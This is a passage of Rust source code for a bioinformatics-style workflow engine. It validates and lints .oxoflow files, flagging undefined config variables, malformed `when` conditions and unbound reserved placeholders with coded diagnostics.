//! .oxoflow file format specification, validation, formatting, and linting.
// Accesses deprecated `Rule::threads` / `Rule::memory` for linting and
// canonical formatting output.
#![allow(deprecated)]
//!
//! This module provides utilities for working with .oxoflow files beyond
//! basic TOML parsing — including deep validation, best-practice linting,
//! canonical formatting, and format version management.

use crate::config::WorkflowConfig;
use crate::config::expand_config_vars_in_path;
use crate::dag::WorkflowDag;
use crate::rule::{EnvironmentSpec, Rule};
use regex::Regex;
use serde::{Deserialize, Serialize};
use std::sync::LazyLock;

/// Matches a `wildcard.<key>` reference inside a `when` expression (the
/// per-instance pair/group binding vocabulary, including metadata keys).
static WHEN_WILDCARD_REF_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"wildcard\.(\w+)").expect("valid when-wildcard regex"));

/// Matches indexed `{input[N]}` / `{output[N]}` references in shell or
/// script text (issue #830: out-of-range indices are never substituted).
static IO_INDEXED_PLACEHOLDER_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\{(input|output)\[(\d+)\]\}").expect("valid io-index regex"));

/// Matches named `{input.key}` / `{output.key}` references in shell or
/// script text (issue #830: keys the rule does not declare are never
/// substituted). Key charset excludes braces and whitespace — braces
/// would be a nested placeholder, whitespace means it is shell text
/// (e.g. awk `'{...}'`) rather than a reference.
static IO_NAMED_PLACEHOLDER_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\{(input|output)\.([^{}\s]+)\}").expect("valid io-named regex"));

/// Matches Snakemake-style inline wildcard constraints (`{sample:[A-Z]+}`)
/// in input/output patterns. The engine's wildcard grammar is
/// `\{(\w+)\}` only — a `:`-carrying brace group is never parsed as a
/// wildcard, so it stays literal brace text and the tool fails on a path
/// that looks valid. Surfaces as diagnostic `E021` (defense-in-depth,
/// mirroring E004/E020).
static INLINE_WILDCARD_CONSTRAINT_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\{(\w+):[^}]+\}").expect("valid inline-wildcard-constraint regex")
});

/// Matches dotted `{namespace.key}` references in shell or script text —
/// candidate W039 tokens (issue #142 H1 parity: a `{metadata.batch}` typo
/// for `{meta.batch}` is never substituted, and unlike the bare-token and
/// `[[values]]` analogs nothing warns). Namespace charset excludes braces
/// and whitespace — braces would be a nested placeholder, whitespace means
/// it is shell text (e.g. awk `'{...}'`) rather than a reference; the
/// first character must be alphabetic/underscore so numeric braces like
/// `{1.5}` never match. Whether the namespace is recognized is decided by
/// `RECOGNIZED_PLACEHOLDER_NAMESPACES`, not by this pattern.
static DOTTED_PLACEHOLDER_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\{([a-zA-Z_]\w*)\.([^{}\s]+)\}").expect("valid dotted regex"));

/// Current .oxoflow format specification version.
pub const FORMAT_VERSION: &str = "1.0";

/// Severity level for validation and lint messages.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
pub enum Severity {
    /// Informational note.
    Info,
    /// Suggestion for improvement.
    Warning,
    /// Must be fixed for the workflow to be valid.
    Error,
}

impl std::fmt::Display for Severity {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Severity::Info => write!(f, "info"),
            Severity::Warning => write!(f, "warning"),
            Severity::Error => write!(f, "error"),
        }
    }
}

/// A single diagnostic message from validation or linting.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Diagnostic {
    /// Severity of the issue.
    pub severity: Severity,
    /// Human-readable message.
    pub message: String,
    /// Optional rule name this diagnostic relates to.
    pub rule: Option<String>,
    /// Diagnostic code for programmatic handling (e.g. "E001", "W001").
    pub code: String,
    /// Optional suggestion for how to fix the issue.
    #[serde(default)]
    pub suggestion: Option<String>,
    /// Optional synthesized command that mechanically converts the produced
    /// value into the expected one (BioTypes). Present only when the checker
    /// could synthesize a concrete coercion rule; `None` otherwise.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub coercion_rule: Option<String>,
}

impl std::fmt::Display for Diagnostic {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "[{}] {}: {}", self.code, self.severity, self.message)?;
        if let Some(ref rule) = self.rule {
            write!(f, " (rule: {})", rule)?;
        }
        if let Some(ref suggestion) = self.suggestion {
            write!(f, " — hint: {}", suggestion)?;
        }
        if let Some(ref coercion) = self.coercion_rule {
            write!(f, " — coercion: {}", coercion)?;
        }
        Ok(())
    }
}

/// Result of validating a workflow file.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ValidationResult {
    /// Whether the workflow is valid (no errors).
    pub valid: bool,
    /// List of diagnostic messages.
    pub diagnostics: Vec<Diagnostic>,
    /// Format version detected.
    pub format_version: String,
}

impl ValidationResult {
    /// Returns true if there are any errors.
    pub fn has_errors(&self) -> bool {
        self.diagnostics
            .iter()
            .any(|d| d.severity == Severity::Error)
    }

    /// Returns only error diagnostics.
    pub fn errors(&self) -> Vec<&Diagnostic> {
        self.diagnostics
            .iter()
            .filter(|d| d.severity == Severity::Error)
            .collect()
    }

    /// Returns only warning diagnostics.
    pub fn warnings(&self) -> Vec<&Diagnostic> {
        self.diagnostics
            .iter()
            .filter(|d| d.severity == Severity::Warning)
            .collect()
    }
}

/// Perform deep validation of a workflow configuration.
///
/// Goes beyond basic TOML parsing to check:
/// - Required fields and valid types
/// - Rule name conventions
/// - Input/output pattern validity
/// - DAG cycle detection
/// - Resource constraint consistency
/// - Environment specification validity
/// - Wildcard consistency between inputs and outputs
///
/// E005: references to undefined config variables across a rule's shell,
/// script, input/output paths, and `when` condition.
///
/// The single source of truth shared by `validate` (E005 diagnostics) and
/// `run`/`dry-run` (hard gate before execution, issue #142 H1): a typo'd
/// config key must never silently expand to the literal placeholder text
/// and exit 0 with wrong data. `when` conditions reference keys bare
/// (`config.enabled`), the other surfaces use the `{config.key}` brace form.
/// Best-effort recovery of the offending environment field's value for
/// the E016 message (shell_risk returns only the field name + character).
fn environment_field_value(env: &EnvironmentSpec, field: &str) -> String {
    let value = match field {
        "conda" => env.conda.as_deref(),
        "mamba" => env.mamba.as_deref(),
        "pixi" => env.pixi.as_deref(),
        "docker" => env.docker.as_deref(),
        "singularity" => env.singularity.as_deref(),
        "venv" => env.venv.as_deref(),
        "conda_prefix" => env.conda_prefix.as_deref(),
        "mamba_prefix" => env.mamba_prefix.as_deref(),
        "venv_requirements" => env.venv_requirements.as_deref(),
        _ => None,
    };
    value.unwrap_or_default().to_string()
}

/// W030: `regex_extract(path, pattern, group?)` call-shape checks for
/// `when` strings (issue #312) — wrong arity, non-numeric group, or an
/// uncompilable pattern is a silent always-false gate at execution time,
/// so the authoring error must be loud at validate/lint time.
fn lint_regex_extract_calls(when: &str, rule: &Rule, diagnostics: &mut Vec<Diagnostic>) {
    let bytes = when.as_bytes();
    let needle = b"regex_extract(";
    let mut quotes = crate::executor::process::QuoteState::default();
    let mut i = 0usize;
    while i + needle.len() <= bytes.len() {
        quotes.advance(bytes, i);
        if !quotes.in_quote() && &bytes[i..i + needle.len()] == needle {
            // The call spans multiple quoted arguments — parse the parens
            // and args from the FULL string (the scanners are quote-aware).
            // `find_matching_paren` scans text AFTER the opening paren.
            let open = i + needle.len() - 1;
            let Some(close) = crate::executor::process::find_matching_paren(&when[open + 1..])
            else {
                i += needle.len();
                continue;
            };
            let parts =
                crate::executor::process::split_top_level_commas(&when[open + 1..open + 1 + close]);
            let mut reason: Option<String> = None;
            if parts.len() != 2 && parts.len() != 3 {
                reason = Some(format!("{} arguments (expected 2 or 3)", parts.len()));
            }
            if reason.is_none() && parts.len() == 3 {
                let group = crate::executor::process::strip_matching_quotes(parts[2].trim()).trim();
                if group.parse::<usize>().is_err() {
                    reason = Some(format!("group '{}' is not a number", parts[2].trim()));
                }
            }
            if reason.is_none() && parts.len() >= 2 {
                let pattern = crate::executor::process::strip_matching_quotes(parts[1].trim());
                if regex::Regex::new(&format!("(?m){pattern}")).is_err() {
                    reason = Some("pattern does not compile".to_string());
                }
            }
            if let Some(reason) = reason {
                diagnostics.push(Diagnostic {
                    severity: Severity::Warning,
                    message: format!(
                        "when condition has a malformed regex_extract call: {reason} — the gate silently evaluates false at execution time"
                    ),
                    rule: Some(rule.name.clone()),
                    code: "W030".to_string(),
                    suggestion: Some(
                        "use regex_extract('path', 'pattern', group?) with a numeric group \
                         (default 0 = whole match)"
                            .to_string(),
                    ),
                    coercion_rule: None,
                });
            }
            i = open + 1 + close + 1;
        } else {
            i += 1;
        }
    }
}

/// E018 (issue #791): a bare identifier in `when` — anything outside the
/// condition vocabulary (`config.*`, `wildcard.*`, `{...}` placeholders,
/// the built-in functions, `true`/`false`) — falls through every evaluator
/// handler to its default-true fallback, so the rule silently RUNS. Every
/// other unresolved-reference path is fail-closed (E005, absent-key
/// truthiness, snparcher-incident wildcard comparison), so an unrecognized
/// atom must be loud at validate/lint time, not exit-0 at run time.
fn lint_when_bare_identifiers(when: &str, rule: &Rule, diagnostics: &mut Vec<Diagnostic>) {
    const KNOWN_FNS: [&str; 6] = [
        "len",
        "file_exists",
        "regex_extract",
        "reads_count",
        "wc_lines",
        "file_size",
    ];
    for span in crate::executor::process::unquoted_spans(when) {
        let chars: Vec<char> = span.chars().collect();
        let mut i = 0usize;
        let mut brace_depth = 0usize;
        while i < chars.len() {
            match chars[i] {
                '{' => {
                    brace_depth += 1;
                    i += 1;
                }
                '}' => {
                    brace_depth = brace_depth.saturating_sub(1);
                    i += 1;
                }
                c if c.is_ascii_alphabetic() || c == '_' => {
                    let start = i;
                    while i < chars.len() && (chars[i].is_ascii_alphanumeric() || chars[i] == '_') {
                        i += 1;
                    }
                    // `{sample}`-style placeholder vocabulary is expanded at
                    // plan time — never a bare atom.
                    if brace_depth > 0 {
                        continue;
                    }
                    let ident: String = chars[start..i].iter().collect();
                    let prev = if start == 0 { ' ' } else { chars[start - 1] };
                    let next = if i < chars.len() { chars[i] } else { ' ' };
                    // Dotted members are the E005 scanner's job; the
                    // `config.`/`wildcard.` namespace heads are vocabulary.
                    if prev == '.' || (next == '.' && (ident == "config" || ident == "wildcard")) {
                        continue;
                    }
                    // Known function heads are vocabulary; an unknown
                    // `name(` is exactly as fail-open as a bare atom.
                    if next == '(' && KNOWN_FNS.contains(&ident.as_str()) {
                        continue;
                    }
                    if ident == "true" || ident == "false" {
                        continue;
                    }
                    diagnostics.push(Diagnostic {
                        severity: Severity::Error,
                        message: format!(
                            "when condition uses unrecognized bare identifier '{ident}' - the gate would silently evaluate true and the rule would run"
                        ),
                        rule: Some(rule.name.clone()),
                        code: "E018".to_string(),
                        suggestion: Some(format!(
                            "reference config keys as 'config.{ident}' (define them in [config]), or use a quoted literal, a {{...}} placeholder, or a built-in function (len/file_exists/regex_extract/reads_count/wc_lines/file_size)"
                        )),
                        coercion_rule: None,
                    });
                }
                _ => i += 1,
            }
        }
    }
}

pub fn undefined_config_refs(rule: &Rule, config: &WorkflowConfig) -> Vec<Diagnostic> {
    let mut diagnostics = Vec::new();
    // Compiled once per process, not once per rule: this function runs for
    // every rule in every validate/lint pass.
    static CONFIG_REF_RE: LazyLock<regex::Regex> =
        LazyLock::new(|| regex::Regex::new(r"\{config\.(\w+)\}").expect("valid regex"));
    static WHEN_REF_RE: LazyLock<regex::Regex> =
        LazyLock::new(|| regex::Regex::new(r"config\.(\w+)").expect("valid regex"));
    let config_ref_re = &*CONFIG_REF_RE;
    let when_ref_re = &*WHEN_REF_RE;

    let check = |field: &str, text: &str, diagnostics: &mut Vec<Diagnostic>| {
        for cap in config_ref_re.captures_iter(text) {
            let key = &cap[1];
            if config.get_config_value(key).is_none() {
                diagnostics.push(Diagnostic {
                    severity: Severity::Error,
                    message: format!("{field} references undefined config variable '{key}'"),
                    rule: Some(rule.name.clone()),
                    code: "E005".to_string(),
                    suggestion: Some(format!("define '{key}' in the [config] section")),
                    coercion_rule: None,
                });
            }
        }
    };

    if let Some(ref shell) = rule.shell {
        check("shell command", shell, &mut diagnostics);
    }
    if let Some(ref script) = rule.script {
        check("script path", script, &mut diagnostics);
    }
    for output in &rule.output {
        check("output path", output, &mut diagnostics);
    }
    for input in &rule.input {
        check("input path", input, &mut diagnostics);
    }
    // #529: the runtime config-expands more fields than the original scan
    // covered — `log` renders with the same wildcard + config expansion as
    // every other path, `pre_exec`/`on_success`/`on_failure` are
    // placeholder-rendered like the main command, `benchmark` expands at
    // fan-out, and `output_pattern` is config-expanded before discovery.
    // A typo'd key silently expanded to the literal placeholder text and
    // the run proceeded — exactly what E005 exists to catch.
    if let Some(ref log) = rule.log {
        check("log path", log, &mut diagnostics);
    }
    if let Some(ref benchmark) = rule.benchmark {
        check("benchmark path", benchmark, &mut diagnostics);
    }
    if let Some(ref output_pattern) = rule.output_pattern {
        check("output_pattern", output_pattern, &mut diagnostics);
    }
    for (field, hook) in rule.lifecycle_hooks() {
        if let Some(hook) = hook {
            check(field, hook, &mut diagnostics);
        }
    }
    if let Some(ref when) = rule.when {
        // Quote-aware scan (issue #312): `config.<key>` text inside a
        // quoted argument — e.g. a `regex_extract` pattern matching a
        // settings dump — is a string literal, not a variable reference.
        for span in crate::executor::process::unquoted_spans(when) {
            for cap in when_ref_re.captures_iter(&span) {
                let key = &cap[1];
                if config.get_config_value(key).is_none() {
                    diagnostics.push(Diagnostic {
                        severity: Severity::Error,
                        message: format!(
                            "when condition references undefined config variable '{key}'"
                        ),
                        rule: Some(rule.name.clone()),
                        code: "E005".to_string(),
                        suggestion: Some(format!("define '{key}' in the [config] section")),
                        coercion_rule: None,
                    });
                }
            }
        }
        // W030 (issue #312): a malformed `regex_extract(...)` call is a
        // silent always-false gate at execution time — authoring errors
        // must be loud at validate/lint time.
        lint_regex_extract_calls(when, rule, &mut diagnostics);
        // E018 (issue #791): an unrecognized bare identifier falls through
        // to the evaluator's default-true fallback — the rule silently RUNS.
        lint_when_bare_identifiers(when, rule, &mut diagnostics);
        // `len(config.<key>)` (issue #252): a length comparison against a
        // non-numeric literal is a silent always-false — flag it.
        static LEN_REF_RE: LazyLock<regex::Regex> = LazyLock::new(|| {
            regex::Regex::new(
                r#"len\(\s*config\.(\w+)\s*\)\s*(==|!=|>=|<=|>|<)\s*(?:'([^']*)'|"([^"]*)"|([^&|)]+))"#,
            )
            .expect("valid regex")
        });
        for cap in LEN_REF_RE.captures_iter(when) {
            let rhs = cap
                .get(3)
                .or_else(|| cap.get(4))
                .or_else(|| cap.get(5))
                .map(|m| m.as_str().trim())
                .unwrap_or("");
            if rhs.parse::<i64>().is_err() {
                diagnostics.push(Diagnostic {
                    severity: Severity::Warning,
                    message: format!(
                        "len(config.{}) comparison against '{}' is not numeric - len() compares element counts and always evaluates false here",
                        &cap[1],
                        rhs
                    ),
                    rule: Some(rule.name.clone()),
                    code: "W029".to_string(),
                    suggestion: Some(
                        "compare against a whole number, e.g. len(config.key) > 0".to_string(),
                    ),
                    coercion_rule: None,
                });
            }
        }
    }
    diagnostics
}

/// Human-readable E005 findings for a whole workflow: every rule's
/// [`undefined_config_refs`] rendered as `rule '<name>': <message> (<fix>)`.
///
/// Single source of truth shared by the CLI plan-time gate (`run`/`dry-run`)
/// and the web run-admission path (issue #1289), so an undefined `{config.*}`
/// reference is reported identically and can never be admitted by one surface
/// after another has rejected it. Empty result means the workflow is clean.
#[must_use]
pub fn undefined_config_findings(config: &WorkflowConfig) -> Vec<String> {
    config
        .rules
        .iter()
        .flat_map(|rule| undefined_config_refs(rule, config))
        .map(|d| {
            format!(
                "rule '{}': {} ({})",
                d.rule.as_deref().unwrap_or("<unknown>"),
                d.message,
                d.suggestion.unwrap_or_default()
            )
        })
        .collect()
}

/// E024 (issue #1463 F1; narrowed by review F1/F2/F3): an engine-reserved
/// placeholder that can never be bound on the surface it appears on.
///
/// The scan set mirrors what the execution-time gate actually inspects
/// (`process.rs` `gate_texts`) plus the output-pattern gate and the authored
/// transform stages that become those texts after expansion:
///
/// - rendered command text — shell, script path, lifecycle hooks,
///   `log`/`benchmark` paths, transform map shell, transform combine shell
///   (the only place `{chunks}` is injected);
/// - `envvars` values (wildcard-expanded, then exported into the gated
///   command line without the rendered-command substitutions);
/// - string parameter values interpolated through `{params.<key>}` (after
///   placeholder resolution, so a reserved token always survives);
/// - output patterns (the output-path gate rejects any survivor).
///
/// Inputs and `when` conditions are deliberately NOT scanned (review F1):
/// a reserved token there only reaches the gate when a command interpolates
/// it, so claiming a runtime failure would be false. `{log[N]}` for N > 0 is
/// flagged even with `log =` declared, because the renderer substitutes only
/// `{log}`/`{log[0]}` (review F3).
#[must_use]
pub fn reserved_placeholder_refs(rule: &Rule, config: &WorkflowConfig) -> Vec<Diagnostic> {
    reserved_placeholder_scan(rule, config)
        .into_iter()
        .map(|(diagnostic, _)| diagnostic)
        .collect()
}

/// Stable phrase identifying the E024 sub-class for a `{values.<name>}`
/// reference that no declared `[[values]]` table or fan-out binding of the
/// rule supplies (issue #1477). Shared by the diagnostic text and
/// [`is_values_namespace_placeholder_diagnostic`], so the `validate
/// --as-include` skip cannot drift from what the scan emits.
pub const VALUES_NAMESPACE_DIAGNOSTIC_MARKER: &str = "values-namespace placeholder";

/// Stable phrase identifying the OTHER values-namespace E024 sub-class: a
/// `{values.<name>}` reference on a surface that never receives the
/// namespaced expansion (`envvars`, string parameter values, `benchmark`).
/// That defect is parent-context-independent — no host declaration can bind
/// such a token — so `validate --as-include` must NOT skip it (final review
/// of #1477).
pub const VALUES_NAMESPACE_SURFACE_DIAGNOSTIC_MARKER: &str =
    "never applies the values-namespace expansion";

/// Whether `diagnostic` is the PARENT-DEPENDENT unbound `{values.<name>}`
/// E024 finding (a declared table or fan-out binding may supply the name).
///
/// `validate --as-include` skips this sub-class like E010/W020: a fragment
/// may reference a `[[values]]` table or fan-out binding declared by the
/// host workflow, so its standalone absence is not a fragment defect (a
/// fragment also does not declare the parent's sample/values domains, which
/// is why SCI-AGG-RACE is skipped there). The
/// [`is_values_namespace_surface_diagnostic`] sub-class is deliberately not
/// matched here: those surfaces never resolve the namespace, parent context
/// or not.
#[must_use]
pub fn is_values_namespace_placeholder_diagnostic(diagnostic: &Diagnostic) -> bool {
    diagnostic.code == "E024"
        && diagnostic
            .message
            .contains(VALUES_NAMESPACE_DIAGNOSTIC_MARKER)
}

/// Whether `diagnostic` is the non-expanded-surface `{values.<name>}` E024
/// finding (`envvars` value, string parameter value, `benchmark` path).
/// `validate --as-include` keeps this defect: no host declaration can bind
/// the namespaced form there.
#[must_use]
pub fn is_values_namespace_surface_diagnostic(diagnostic: &Diagnostic) -> bool {
    diagnostic.code == "E024"
        && diagnostic
            .message
            .contains(VALUES_NAMESPACE_SURFACE_DIAGNOSTIC_MARKER)
}

/// The static scan behind [`reserved_placeholder_refs`], tagging findings
/// that are UNCONDITIONAL: a bare reserved token in an output path is
/// rejected by the output-path gate even when `strict_placeholders` is
/// disabled (the bare-token residual check is not switchable), so the
/// plan-time gate must fail on it regardless of the escape hatch.
fn reserved_placeholder_scan(rule: &Rule, config: &WorkflowConfig) -> Vec<(Diagnostic, bool)> {
    use crate::executor::placeholder_gate::{ReservedCheck, ReservedSurface};

    let has_log = rule.log.is_some();
    let has_memory = rule.effective_memory().is_some() || config.defaults.memory.is_some();

    // Names this rule's fan-out actually binds during expansion — the same
    // declaration model W041 uses (`rule_fanout_bindings`), plus the
    // arbitrary wildcard names a sample/pairs pattern can capture. A
    // reserved-looking token named after one of these IS bound at run time,
    // so E024 must stay silent (issue #1463 delta review item 2).
    let mut fanout_bound = config.fanout_bound_names(rule);
    for pattern in [
        config.workflow.sample_pattern.as_deref(),
        config.workflow.pairs_pattern.as_deref(),
    ]
    .into_iter()
    .flatten()
    {
        fanout_bound.extend(crate::wildcard::extract_wildcards(pattern));
    }

    // The `values.` prefix is unambiguous engine syntax (unlike a bare
    // `{name}`, which may be a shell literal), so an unbound
    // `{values.<name>}` can never be resolved — the same guaranteed
    // execution-time failure class E024 reports for reserved tokens (issue
    // #1477). "Unbound" is the fan-out combos `expand_values_namespace`
    // actually resolves: declared `[[values]]` tables, pair/group metadata
    // columns, `sample`/`group`, input_groups keys, and producer-discovered
    // wildcards on the producer's actual consumers — NOT scatter variables
    // (the scatter pass is wildcard-only; both reviews of #1477).
    let value_table_names: std::collections::BTreeSet<&str> = config
        .values
        .iter()
        .map(|value| value.name.as_str())
        .collect();
    // Every name `{values.<name>}` can bind from this rule, including the
    // scatter- and consumer-precision the raw bound set over-approximates
    // (issue #1477 re-review).
    let values_namespace_bound = config.values_namespace_bound_names(rule);
    // An UNEXPANDED `input_groups` rule discovers its binding keys at plan
    // time, so validate/lint cannot judge them (W041 returns early for the
    // same reason). The expanded instances carry `instance_bindings`, so
    // the plan-time gate still judges a residual token there.
    let input_groups_domain_unexpanded = !config.expanded && !rule.input_groups.is_empty();

    let mut texts: Vec<(&'static str, ReservedSurface, &str)> = Vec::new();
    // Texts that go through `render_shell_command` — the set a string
    // parameter or input pattern must be interpolated from to reach the
    // gated command.
    let mut rendered_refs: Vec<&str> = Vec::new();
    // The subset whose `{input…}` interpolation refers to the rule's
    // AUTHORED input patterns. A transform's combine shell is excluded:
    // its input is the generated chunk-output list, not the authored
    // pattern (issue #1463 delta review item 1).
    let mut input_refs: Vec<&str> = Vec::new();
    if let Some(transform) = &rule.transform {
        // The authored top-level `shell` is replaced by the transform
        // expansion; map and combine are what actually execute. Every
        // generated map rule keeps the AUTHORED input (`config/expand.rs`
        // assigns `map_rule.input = map_input`), so a map shell's
        // `{input}` interpolates it.
        texts.push((
            "transform map shell",
            ReservedSurface::Rendered,
            transform.map.as_str(),
        ));
        rendered_refs.push(transform.map.as_str());
        input_refs.push(transform.map.as_str());
        if let Some(shell) = transform
            .combine
            .as_ref()
            .and_then(|combine| combine.shell.as_deref())
        {
            texts.push((
                "transform combine shell",
                ReservedSurface::CombineShell,
                shell,
            ));
            rendered_refs.push(shell);
        }
    } else if let Some(shell) = rule.shell.as_deref() {
        texts.push(("shell command", ReservedSurface::Rendered, shell));
        rendered_refs.push(shell);
        input_refs.push(shell);
    }
    // A script path is rendered (and its command gated) even when a
    // transform rule also declares a map shell — the executor concatenates
    // both commands.
    if let Some(script) = rule.script.as_deref() {
        texts.push(("script path", ReservedSurface::Rendered, script));
        rendered_refs.push(script);
        input_refs.push(script);
    }
    for (field, hook) in rule.lifecycle_hooks() {
        if let Some(hook) = hook {
            texts.push((field, ReservedSurface::Rendered, hook));
            rendered_refs.push(hook);
            input_refs.push(hook);
        }
    }
    if let Some(log) = rule.log.as_deref() {
        texts.push(("log path", ReservedSurface::LogPath, log));
        rendered_refs.push(log);
        input_refs.push(log);
    }
    if let Some(benchmark) = rule.benchmark.as_deref() {
        texts.push(("benchmark path", ReservedSurface::BenchmarkPath, benchmark));
        rendered_refs.push(benchmark);
        input_refs.push(benchmark);
    }
    for value in rule.envvars.values() {
        texts.push(("envvars value", ReservedSurface::EnvValue, value));
    }
    for output in rule.output.iter() {
        texts.push(("output path", ReservedSurface::OutputPath, output));
    }
    // A string parameter reaches the gated command only when a rendered
    // text interpolates `{params.<key>}`; its value is substituted AFTER
    // placeholder resolution, so a reserved token there always survives.
    for (key, value) in &rule.params {
        let toml::Value::String(text) = value else {
            continue;
        };
        let marker = format!("{{params.{key}}}");
        if rendered_refs
            .iter()
            .any(|rendered| rendered.contains(&marker))
        {
            texts.push(("parameter value", ReservedSurface::ParameterValue, text));
        }
    }
    // An input pattern reaches the gated command only when a MAP-routed
    // text interpolates it — `{input}` (all patterns), `{input[i]}`, or
    // the map-form `{input.<key>}`. Input substitution happens AFTER the
    // `{log}`/`{memory}` replacements, so a reserved token inside the
    // pattern always survives. A transform rule's generated map rules keep
    // the authored input, so the same rule applies there; only the combine
    // shell is excluded (`input_refs`), because its `{input}` is the chunk
    // list (issue #1463 delta review item 1).
    let uses_all_inputs = input_refs.iter().any(|text| text.contains("{input}"));
    for index in 0..rule.input.len() {
        let indexed = format!("{{input[{index}]}}");
        let used = uses_all_inputs
            || input_refs
                .iter()
                .any(|text| text.contains(indexed.as_str()));
        if used && let Some(pattern) = rule.input.get_index(index) {
            texts.push(("input path", ReservedSurface::InputPath, pattern.as_str()));
        }
    }
    if let crate::rule::FilePatterns::Map(map) = &rule.input {
        for (key, pattern) in map {
            let marker = format!("{{input.{key}}}");
            if input_refs.iter().any(|text| text.contains(&marker)) {
                texts.push(("input path", ReservedSurface::InputPath, pattern.as_str()));
            }
        }
    }

    let mut diagnostics = Vec::new();
    let mut seen: std::collections::BTreeSet<(String, String)> = Default::default();
    for (description, surface, text) in texts {
        let scanned = crate::wildcard::strip_shell_comments(text);
        let mut tokens: Vec<String> =
            crate::executor::placeholder_gate::stale_placeholders(&scanned)
                .into_iter()
                .map(|stale| stale.token)
                .collect();
        if surface == ReservedSurface::OutputPath {
            // Bare `{input}`/`{output}` are engine placeholders, but the
            // scanner's I/O namespace requires a selector, so the
            // output-surface scan must look for them explicitly; the
            // output-path gate rejects both at execution (issue #1463
            // delta review item 2).
            for token in ["{input}", "{output}"] {
                if crate::executor::placeholder_gate::contains_placeholder_token(&scanned, token)
                    && !tokens.iter().any(|existing| existing == token)
                {
                    tokens.push(token.to_string());
                }
            }
        }
        for token in tokens {
            // A fan-out-bound name is substituted at expansion, so the token
            // is not unbound — W041's binding model (review item 2).
            if let Some(name) = bare_engine_token_name(&token)
                && fanout_bound.contains(name)
            {
                continue;
            }
            // Surfaces the fan-out pass never values-expands (review of
            // issue #1477): `envvars` values, string parameter values, and
            // the `benchmark` path only ever receive bare wildcard
            // substitutions, so a `{values.<name>}` reference there is
            // unbound EVEN when a declared table or combo binding supplies
            // the same name on the command surfaces. Flagging it here keeps
            // validate/lint/dry-run in step with the execution-time gate.
            if values_namespace_token_name(&token).is_some() && !surface.values_namespace_expanded()
            {
                let fix = match surface {
                    ReservedSurface::EnvValue => "environment-variable values are \
                         wildcard-expanded but never values-namespace-expanded — move the \
                         reference into the rule's shell, or remove it"
                        .to_string(),
                    ReservedSurface::ParameterValue => "string parameter values are \
                         interpolated after placeholder resolution and never \
                         values-namespace-expanded — reference the value from the rule's \
                         shell instead"
                        .to_string(),
                    ReservedSurface::BenchmarkPath => "the benchmark path is rendered with \
                         wildcard substitutions only, never the values namespace — use a \
                         concrete path or a declared wildcard"
                        .to_string(),
                    _ => "move the reference to a surface that receives the \
                          values-namespace expansion"
                        .to_string(),
                };
                if seen.insert((token.clone(), fix.clone())) {
                    diagnostics.push((
                        Diagnostic {
                            severity: Severity::Error,
                            message: format!(
                                "references `{token}` in {description}, a surface where the \
                                 engine {VALUES_NAMESPACE_SURFACE_DIAGNOSTIC_MARKER} (even a \
                                 declared `[[values]]` table or fan-out binding cannot bind \
                                 it) — the execution-time placeholder gate fails the rule \
                                 before it spawns unless `strict_placeholders` is disabled"
                            ),
                            rule: Some(rule.name.clone()),
                            code: "E024".to_string(),
                            suggestion: Some(fix),
                            coercion_rule: None,
                        },
                        false,
                    ));
                }
                continue;
            }
            // An unbound `{values.<name>}` can never be resolved: the
            // namespaced form is engine syntax, not a shell literal (issue
            // #1477). Only names NO binding source can supply are flagged —
            // a declared table, a pair/group metadata column, `sample`/
            // `group`, an input_groups key, or a producer-discovered
            // wildcard on a real consumer all bind this spelling; a scatter
            // variable does NOT (the scatter pass is wildcard-only). The
            // strict_placeholders escape hatch keeps its usual meaning
            // (output paths are no more unconditional here than any other
            // namespaced survivor — the runtime output gate is switchable).
            if let Some(name) = values_namespace_token_name(&token)
                && !value_table_names.contains(name)
                && !values_namespace_bound.contains(name)
                && !input_groups_domain_unexpanded
            {
                // Never advise a declaration the validator rejects: a
                // reserved name (engine placeholder / built-in wildcard)
                // cannot be a `[[values]]` table name.
                let fix = if crate::config::RESERVED_VALUE_NAMES.contains(&name) {
                    format!(
                        "`{name}` is a reserved name — a `[[values]]` table cannot use it; \
                         write the engine placeholder `{{{name}}}` directly, or use a \
                         non-reserved table name"
                    )
                } else {
                    format!(
                        "declare a `[[values]]` table with `name = \"{name}\"`, or correct \
                         the placeholder to a declared table or fan-out binding name"
                    )
                };
                if seen.insert((token.clone(), fix.clone())) {
                    diagnostics.push((
                        Diagnostic {
                            severity: Severity::Error,
                            message: format!(
                                "references the {VALUES_NAMESPACE_DIAGNOSTIC_MARKER} \
                                 `{token}` in {description} but no `[[values]]` table or \
                                 fan-out binding supplies '{name}' — the engine never binds \
                                 it, so the execution-time placeholder gate fails the rule \
                                 before it spawns unless `strict_placeholders` is disabled"
                            ),
                            rule: Some(rule.name.clone()),
                            code: "E024".to_string(),
                            suggestion: Some(fix),
                            coercion_rule: None,
                        },
                        false,
                    ));
                }
                continue;
            }
            let (fix, unconditional) = if surface == ReservedSurface::OutputPath {
                // Bare output-path tokens are rejected unconditionally by
                // the residual-wildcard gate; a namespaced form (e.g.
                // `{log[1]}`) is handled by the switchable survivor gate.
                match output_path_reserved_fix(&token) {
                    Some(fix) => (fix, true),
                    None => match crate::executor::placeholder_gate::reserved_placeholder_check(
                        &token, surface, has_log, has_memory,
                    ) {
                        ReservedCheck::Unbound(fix) => (fix, false),
                        ReservedCheck::Bound | ReservedCheck::NotReserved => continue,
                    },
                }
            } else {
                match crate::executor::placeholder_gate::reserved_placeholder_check(
                    &token, surface, has_log, has_memory,
                ) {
                    ReservedCheck::Unbound(fix) => (fix, false),
                    ReservedCheck::Bound | ReservedCheck::NotReserved => continue,
                }
            };
            // One diagnostic per (token, fix): the same token on two
            // surfaces with the same remedy is one authoring defect.
            if !seen.insert((token.clone(), fix.to_string())) {
                continue;
            }
            let message = if unconditional {
                format!(
                    "references engine-reserved placeholder `{}` in {} where the engine never \
                     substitutes it — `run` rejects the rule before it spawns (output paths are \
                     never placeholder-rendered)",
                    token, description
